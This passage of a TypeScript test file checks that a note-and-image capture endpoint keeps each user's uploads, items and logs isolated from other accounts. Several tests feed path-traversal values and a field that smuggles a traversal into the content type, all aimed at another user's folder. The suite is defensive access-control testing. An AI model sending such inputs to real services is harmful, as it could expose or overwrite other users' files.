    expect(await added(a)).toEqual([]);
    expect(await snapshot(b)).toBe(before);
  });

  it("always saves as the session's user with the database's status", async () => {
    const { id } = await (await capture(a, { kind: "note", note: "x" })).json();
    expect(await itemById(id)).toMatchObject({ user_id: a.id, status: "pending" });
  });

  it("cannot store an upload in another user's folder", async () => {
    const before = await snapshot(b);
    for (const [query, type] of [
      [`?id=${encodeURIComponent(`${b.id}/${randomUUID()}`)}`, "image/png"],
      [`?id=${encodeURIComponent(`../${b.id}/${randomUUID()}`)}`, "image/png"],
      [`?id=..%2F${b.id}%2F${randomUUID()}`, "image/png"],
      [`?id=${b.id}/`, "image/png"],
      [`?path=${encodeURIComponent(b.filePath)}`, "image/png"],
      [`?id=${randomUUID()}&folder=${b.id}`, "image/png"],
      ["", `image/png/../../${b.id}/x`],
    ] as const) {
      const response = await upload(a, PNG, type, { query });
      expect(response.status, query || type).toBeGreaterThanOrEqual(400);
      expect(response.status, query || type).toBeLessThan(500);
    }
    expect(await filesOf(a)).toEqual([a.filePath]);

    // Using B's own item id only names a file in A's folder.
    expect(await stored(a, "image/png", PNG, b.imageItemId)).toBe(b.imageItemId);
    expect(await filesOf(a)).toEqual([a.filePath, `${a.id}/${b.imageItemId}.png`].sort());
    expect(await snapshot(b)).toBe(before);
  });

  // USE-217: the look and storage's trigger read only the uploader's own
  // folder, so another account's file of the same id refuses nothing.
  it("stores B's upload of an id whatever A stored under it, as any type: answered as an unused id is", async () => {
    for (const contentType of ["image/jpeg", "image/png", "image/webp"] as const) {
      const id = await stored(a, "image/png");
      const before = await snapshot(a);
      const sameId = await upload(b, IMAGES[contentType], contentType, { id });
      const unused = await upload(b, IMAGES[contentType], contentType, { id: randomUUID() });
      expect([sameId.status, unused.status], contentType).toEqual([201, 201]);
      expect(await sameId.json()).toEqual({ id, status: "uploaded" });
      expect(Object.keys(await unused.json()).sort()).toEqual(["id", "status"]);
      expect(await filesOf(b)).toContain(`${b.id}/${id}.${IMAGE_TYPES[contentType]}`);
      expect(await snapshot(a)).toBe(before);
    }
  });

  it("cannot attach another user's file or confirm another user's upload", async () => {
    // B has uploaded an image and not yet saved it.
    const pending = { id: await stored(b, "image/png") };
    const before = await snapshot(b);

    // A confirms B's pending upload, and B's already-saved image.
    for (const id of [pending.id, b.imageItemId]) {
      const response = await capture(a, { kind: "image", id, contentType: "image/png" });
      expect(response.status).toBe(400);
      const text = await response.text();
      expect(JSON.parse(text).error).toBe("upload_missing");
      expect(text).not.toContain(b.id);
    }
    expect(await added(a)).toEqual([]);
    expect(await snapshot(b)).toBe(before);

    // B can still save their own upload.
    expect((await capture(b, { kind: "image", id: pending.id, contentType: "image/png" })).status).toBe(201);
    expect(await itemById(pending.id)).toMatchObject({ user_id: b.id, file_path: `${b.id}/${pending.id}.png` });
  });

  it("cannot take over, change or read another user's item by replaying its id", async () => {
    const id = randomUUID();
    expect((await capture(b, { kind: "note", note: `${SENTINEL} belongs to bob`, id })).status).toBe(201);
    const before = await snapshot(b);

    const replies = [
      await capture(a, { kind: "note", note: "overwritten", id }),
      await capture(a, { kind: "link", url: "https://evil.example/", id, skipAi: true }),
      await capture(a, { kind: "note", note: "seeded", id: b.itemId }),
    ];
    for (const response of replies) {
      expect(response.status).toBe(409);
      const text = await response.text();
      expect(JSON.parse(text)).toEqual({ error: "id_conflict", message: expect.any(String) });
      expect(text).not.toContain(SENTINEL);
      expect(text).not.toContain(b.id);
      expect(text).not.toContain(id);
    }

    // The same through the image flow: the file lands in A's folder, the item is refused.
    await stored(a, "image/png", PNG, id);
    expect((await capture(a, { kind: "image", id, contentType: "image/png" })).status).toBe(409);

    expect(await added(a)).toEqual([]);
    expect(await snapshot(b)).toBe(before);
    for (const line of logLines) expect(line).not.toContain(SENTINEL);
  });

  // Threat 47, not prevented: the 409 above tells A that some item has this
  // id. An id that nobody uses is saved instead. The endpoint cannot hide this,
  // because the database API gives the same answer to anyone signed in.
  it("can tell that an id is in use somewhere, as the database API already lets it", async () => {
    const unused = await capture(a, { kind: "note", note: "x", id: randomUUID() });
    const taken = await capture(a, { kind: "note", note: "x", id: b.itemId });
    expect([unused.status, taken.status]).toEqual([201, 409]);

    const direct = await a.client.from("items").insert({ id: b.itemId, kind: "note", user_note_sealed: SEALED_SHAPE });
    expect(direct.error?.code).toBe("23505");
  });

  // The database check and the storage policies are the last line. These
  // tests remove the endpoint's own care (a context that claims to be B while
  // holding A's session, as a bug in the path builder would) and show that the
  // backstops still refuse.
  it("is stopped by the storage policy even if the endpoint built a path in another user's folder", async () => {
    const before = await snapshot(b);
    const confused = sessionContext(b.id, a.client);
    const key = await sessionContext(a.id, a.client).accountKey();
    await expect(storeUpload(confused, key, { contentType: "image/png", bytes: PNG })).rejects.toBeInstanceOf(CaptureBackendError);
    // B's file is invisible to A's session, so it cannot be confirmed either.
    expect(await captureItem(confused, key, { kind: "image", id: b.imageItemId, contentType: "image/png" })).toEqual({ outcome: "upload_missing" });
    expect(await snapshot(b)).toBe(before);
    expect(await filesOf(b)).toEqual([b.filePath]);
  });

  it("is stopped by the database check even if the endpoint tried to attach another user's file", async () => {
    const before = await snapshot(b);
    const mine = sessionContext(a.id, a.client);
    const id = randomUUID();
    for (const file_path of [b.filePath, `${a.id}/../${b.filePath}`, `/${b.filePath}`, `${b.id}/${id}.png`]) {
      await expect(mine.insertItem({ ...NO_WORDS, id, kind: "image", file_path, skip_ai: false })).rejects.toBeInstanceOf(CaptureBackendError);
    }
    // And the insert trigger, the grants and row-level security keep the owner and status out of reach.
    const forged = { id, kind: "note", user_note_sealed: SEALED_SHAPE, skip_ai: false, user_id: b.id, status: "ready" } as never;
    await expect(mine.insertItem(forged)).rejects.toBeInstanceOf(CaptureBackendError);
    expect(await added(a)).toEqual([]);
    expect(await snapshot(b)).toBe(before);

    // Positive case: the same call with A's own path is accepted.
    expect(await mine.insertItem({ ...NO_WORDS, id, kind: "image", file_path: `${a.id}/${id}.png`, skip_ai: false })).toEqual({ outcome: "created", skipAi: false });
  });
});

describe("logs", () => {
  it("carry identifiers and outcomes, and never the link, the note or the user", async () => {
    const id = randomUUID();
    const replies = [
      await capture(a, { kind: "link", url: `https://example.com/${SENTINEL}?key=${SENTINEL}`, note: `${SENTINEL} note`, id }),
      await capture(a, { kind: "link", url: `https://example.com/${SENTINEL}`, id }),
      await capture(a, { kind: "note", note: `${SENTINEL} only` }),
      await capture(a, { kind: "note", note: `${SENTINEL}\u0000` }),
      await capture(a, { kind: "link", url: `gopher://${SENTINEL}.example/` }),
      await capture(a, { kind: "note", note: "x", [SENTINEL]: SENTINEL }),
      await capture(a, { kind: "note", note: SENTINEL }, { headers: { origin: `https://${SENTINEL}.example` } }),
      await capture(a, null, { raw: `{"note":"${SENTINEL}"` }),
      await capture(b, { kind: "note", note: `${SENTINEL} conflict`, id }),
    ];
    expect(replies.map((response) => response.status)).toEqual([201, 200, 201, 400, 400, 400, 403, 400, 409]);
    for (const response of replies) expect(await response.text()).not.toContain(SENTINEL);

    const captureLines = logLines.filter((line) => line.includes('"source":"capture"'));
    expect(captureLines).toHaveLength(9);
    for (const line of logLines) {
      expect(line).not.toContain(SENTINEL);
      expect(line).not.toContain(a.id);
      expect(line).not.toContain(b.id);
    }
    expect(JSON.parse(captureLines[0])).toEqual({ source: "capture", event: "capture", itemId: id, kind: "link", auth: "session", outcome: "created", ms: expect.any(Number) });
    expect(captureLines.map((line) => JSON.parse(line).outcome)).toEqual([
      "created", "duplicate", "created", "invalid_note", "unsupported_url_scheme", "unknown_field", "forbidden_origin", "invalid_json", "conflict",
    ]);
  });
});
